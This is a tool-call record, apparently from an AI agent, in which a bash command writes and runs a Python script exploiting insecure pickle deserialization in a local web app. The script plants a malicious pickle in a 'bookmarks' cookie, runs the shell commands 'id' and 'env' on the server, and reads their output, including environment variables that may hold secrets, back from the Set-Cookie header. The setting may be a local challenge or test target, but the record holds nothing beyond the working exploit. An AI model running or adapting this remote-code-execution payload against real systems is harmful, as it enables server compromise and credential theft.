# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/pk5.py \u003c\u003c'PY'\nimport pickle, base64, http.client\n\nclass R:\n    def __init__(self, cmd):\n        self.cmd = cmd\n    def __reduce__(self):\n        return (eval, (\"__import__('os').popen(%r).read()\" % self.cmd,))\n\ndef enc(o):\n    return base64.b64encode(pickle.dumps(o, protocol=4)).decode()\n\ndef show(tag, cmd):\n    c = enc([R(cmd)])\n    body = 'name=t5\u0026url=http%3A%2F%2Fexample.org%2F'\n    conn = http.client.HTTPConnection('127.0.0.1', 32966, timeout=30)\n    conn.request('POST', '/add', body=body, headers={\n        'Content-Type': 'application/x-www-form-urlencoded',\n        'Cookie': 'user=u1; bookmarks=' + c,\n        'Content-Length': str(len(body)),\n    })\n    r = conn.getresponse()\n    data = r.read().decode('utf-8','replace')\n    print('==', tag, 'status', r.status)\n    for k, v in r.getheaders():\n        if k.lower() == 'set-cookie':\n            print('   Set-Cookie:', v)\n            val = v.split('bookmarks=',1)[-1].split(';')[0]\n            try:\n                print('   decoded:', pickle.loads(base64.b64decode(val)))\n            except Exception as e:\n                print('   decode_err', e)\n    if r.status \u003e= 400:\n        print('   body:', data[:600])\n    conn.close()\n\nshow('id', 'id')\nshow('env', 'env')\nPY\npython3 /tmp/pk5.py","identifier":"rce_reflect_via_cookie","timeout":60}}
```

